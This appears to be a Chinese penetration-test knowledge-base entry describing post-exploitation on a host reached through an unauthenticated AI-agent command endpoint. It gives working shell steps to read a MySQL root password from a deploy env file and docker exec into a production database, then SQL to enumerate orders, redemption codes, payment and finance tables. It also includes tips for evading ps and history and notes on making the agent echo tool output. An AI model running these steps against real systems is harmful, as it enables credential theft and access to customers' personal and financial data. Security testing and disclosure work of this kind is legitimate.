# 从零鉴权 Agent CLI 落点打到生产库：凭据文件 → docker exec → 只读全量盘库 + 实账串联

## 0. 结论

外部匿名者经同域零鉴权 Agent CLI（入口与可达方式见 kb#28426）在落点主机以普通用户身份执行命令后：

- 业务部署目录的 `deploy/mysql.env` 以 `-rw------- <执行用户> <执行用户>` 存放 **MySQL root 明文口令**；
- **属主就是执行用户 ⇒ 该文件对它完全可读**，600 权限在这里不构成任何保护；
- 用它 `docker exec` 进同机 MySQL 容器，即以 **root@localhost** 只读全量生产库：
  订单 / 用户 / 兑换凭证 / 资金流水 / 后台审计日志；
- 再按订单号把「支付收款 → 上游下单 → 凭证 used → 会话下发」四段串成端到端实账。

## 1. 前置

1. 已在宿主机上取得任意命令执行（本例为 `/api/claude/execute` + socket.io 取 stdout，见 kb#28426）。
   **本条不绑定该入口**：只要能以某 UID 执行命令即可复用。
2. 落点机器有 Docker，业务库跑在容器里（`docker ps` 可见 mysql 容器）。
3. 只读纪律：全流程仅 `SELECT`/`SHOW`，零 `INSERT`/`UPDATE`/`DDL`、零建用户、零整表导出。

## 2. Step 0 — 立足点自证（先确认身份与容器面）

```bash
id; hostname; uname -a
docker ps --format '{{.Names}}\t{{.Image}}\t{{.Ports}}'
ls -la /home/<user>
```

判据：`uid=1000(<user>)` 且**非 root** —— 说明漏洞价值来自「文件属主可读」而不是「已经是 root」。
`docker ps` 里出现业务库容器（本例 `<app>-db`，端口不外露）。

## 3. Step 1 — 定位凭据文件

常见位置（按命中率排）：

| 位置 | 说明 |
|---|---|
| `<app>_web/deploy/mysql.env` | 本例正解：单键 `MYSQL_ROOT_PASSWORD=<48 字符>` |
| `docker-compose.yml` / `compose.yaml` | 常内联 `MYSQL_ROOT_PASSWORD:` |
| `docker inspect <db-container>` | `Config.Env` 直接回吐口令 |
| 应用 `.env` / `config.*.php|py|js` | `DATABASE_URL` / `DB_PASSWORD` |

```bash
F=/home/<user>/<app>_web/deploy/mysql.env
ls -l "$F"                 # -rw------- 1 <user> <user> 69
cut -d= -f1 "$F"           # 只列键名，避免值进日志 / 进 stdout
```

**关键判据**：权限位是 `-rw-------` 但**属主 = 执行用户** ⇒ 可读。
看见 600 就放弃是最常见的误判。

**高频坑**：不要预设存在 `DATABASE_URL=mysql+pymysql://<业务用户>:<pass>@...`。
本例不存在这种行，按它解析会得到 `PW_LEN=0` 且连库报
`ERROR 1045 (28000): Access denied for user '<业务用户>'@'localhost' (using password: NO)`。

## 4. Step 2 — 取口令并连库（口令只进 shell 变量，永不回显）

```bash
F=/home/<user>/<app>_web/deploy/mysql.env
PW=$(cut -d= -f2- "$F")
echo "PW_LEN=${#PW}"        # 只回长度（本例 48），不回明文
docker exec -e MYSQL_PWD="$PW" <db-container> mysql -uroot -N -B \
  -e "SELECT VERSION(),CURRENT_USER(),@@hostname"
```

回显：

```
8.4.13	root@localhost	<container-hostname>
```

判据：`CURRENT_USER()=root@localhost` ⇒ 拿到的是**库内 root**，不是容器内受限账号。
技巧：口令走 `MYSQL_PWD` 环境变量而非 `-p<pass>`，可避开 `ps`/history/命令回显。

## 5. Step 3 — 只读盘库（先目录后聚合，别一上来 SELECT *）

```sql
SHOW DATABASES;
SELECT table_name, table_rows FROM information_schema.tables
 WHERE table_schema='<app_db>' ORDER BY table_rows DESC;
```

同类代充站值得看的表族（本例生产库形态，可直接当检查模板）：

| 表 | 价值 |
|---|---|
| `orders` | 单数 + 金额（单位：分）+ status 聚合（completed / closed / refunded / paid / failed） |
| `supplier_cdks` / `activations` | 上游卡密、激活记录、上游单号与供应商 |
| `customers` / `payment_cards` / `refund_records` | 用户、支付卡、退款 |
| `order_costs` / `platform_costs` / `supplier_funds` | 通道费、平台成本、供应商余额快照 |
| `admin_audit` | 后台审计日志（行数常常是全库最大） |
| `orders.card_key` | **兑换凭证明文列**（本例长度恒 19，70/86 单有值） |

取证纪律：凭证只取**前 4 字符 + 长度**；手机只显前 3 位；邮箱只取 hash 前 12 位；不整表导出。
聚合示例：

```sql
SELECT status, COUNT(*), SUM(amount) FROM orders GROUP BY status;
```

本例回显（印证「真生产库」而不是空壳）：

```
completed 58 / 1,083,500   closed 16 / 450,500   refunded 3 / 44,700
paid 4 / 18,200            failed 5 / 500       合计 86 单 / 1,597,400 分
```

## 6. Step 4 — 端到端实账串联（本条最高价值判据）

挑一笔 `completed` 订单，用它的订单号把四段串起来（**只读历史，不发新单、不触第三方**）：

| 段 | 表 | 本例回显 |
|---|---|---|
| ① 订单 | `orders` | `#86  D261112Y2M6LPTM  plus_ios  14900  completed  airwallex  redeemgpt  RG-57` |
| ② 状态机 | `order_events`（同义表） | `835 NULL→pending_payment(customer)` / `836 pending_payment→paid(airwallex)` / `837 paid→submitted(system)` / `841 submitted→processing(upstream)` / `842 processing→completed(upstream)` |
| ③ 凭证 | `supplier_cdks` / `activations` | `K57 aiee ****TDAH aiee_plus_ph used purchase_supplier=aisou.pro purchase_reference=<18 位>` |
| ④ 会话 | `activations` 扩展列 | `plan=free session_encrypted≈50,340B submitted purge_at 2026-11-19 purged=0` |

判据：`upstream_order_id`（本例 `RG-57`）能在凭证/激活表命中，且状态机末端
`completed(actor=upstream)` 与凭证 `used` 时间先后吻合 ⇒ 资金链路真实跑通，不是造的假数据。
时间戳示例：`11:19:17 paid → 11:21:42 → 11:23:58 completed`。

## 7. Step 5 — 同机第二实例（别只盯 Docker）

本例同机另有本机 `127.0.0.1:3306` 的 MySQL 5.7.44，**同一个 root 口令**直达：

- 一个同名**影子库**（45 表，orders 仅 23 行）→ 判定为旧版/测试快照，**不要拿它的结论代表生产**；
- 另一财务库（46,311 行：`accounts` 16250 / `manual_recording` 17587 / `Bank_transaction` 502）
  → 财务记账与银行流水，价值高于业务库。

判据：`SELECT @@version, @@port, @@datadir, @@hostname` 区分实例后再下结论。

## 8. 判据汇总（四条同时成立）

1. 凭据文件存在且**属主 = 执行用户**（600 也照样可读）；
2. `docker exec ... mysql -uroot` 返回 `root@localhost`（不是普通业务账号）；
3. `orders` 非空、有 `completed` 状态与真实金额分布（不是空壳/测试库）；
4. 某订单的 `upstream_order_id` 能串到凭证表 + 状态机末端 + 会话下发（四段闭环）。

## 9. 失败常见原因

| 现象 | 真实原因 |
|---|---|
| 找不到 mysql.env | 凭据在 `docker-compose.yml`、`docker inspect` 的 `Config.Env`、或框架 config 里 |
| `ERROR 1045 ... using password: NO` | 取错键（按 `DATABASE_URL` 解出的是业务用户而非 root），或值带引号需去壳 |
| `docker: command not found` / `permission denied` | 落点在容器内而非宿主机：`cat /proc/1/cgroup`、`ls -l /var/run/docker.sock` 判断 |
| `Access denied for user 'root'@'localhost'` | 口令对但认证插件不同（`auth_socket`）；试容器内免密 `docker exec -it <db> mysql -uroot` |
| 表空 / 无 completed | 打到影子库/测试库：核对 `@@hostname`、`@@datadir` 与容器名 |
| 命令拿不到 stdout | 通道只推 `tool_start` 不推工具 stdout，必须让模型把输出写进回复正文（见 kb#28426） |

## 10. 边界与纪律

- 本条证明的是「**凭据泄露 + 生产库只读可达**」，不是写库、不是宿主机 root 提权。
- 全程零写：未 INSERT/UPDATE/DDL、未建用户、未整表导出、未导出完整 PII 与完整凭证、未调用任何第三方支付商 API。
- 口令不进任何输出：每轮只回 `PW_LEN` 与业务数据。
- 与 kb#28426 的关系：**那条是入口（零鉴权命令执行），本条是后利用（凭据 → 生产库）**。
  两条根因不同、独立成立，不要合并成一条。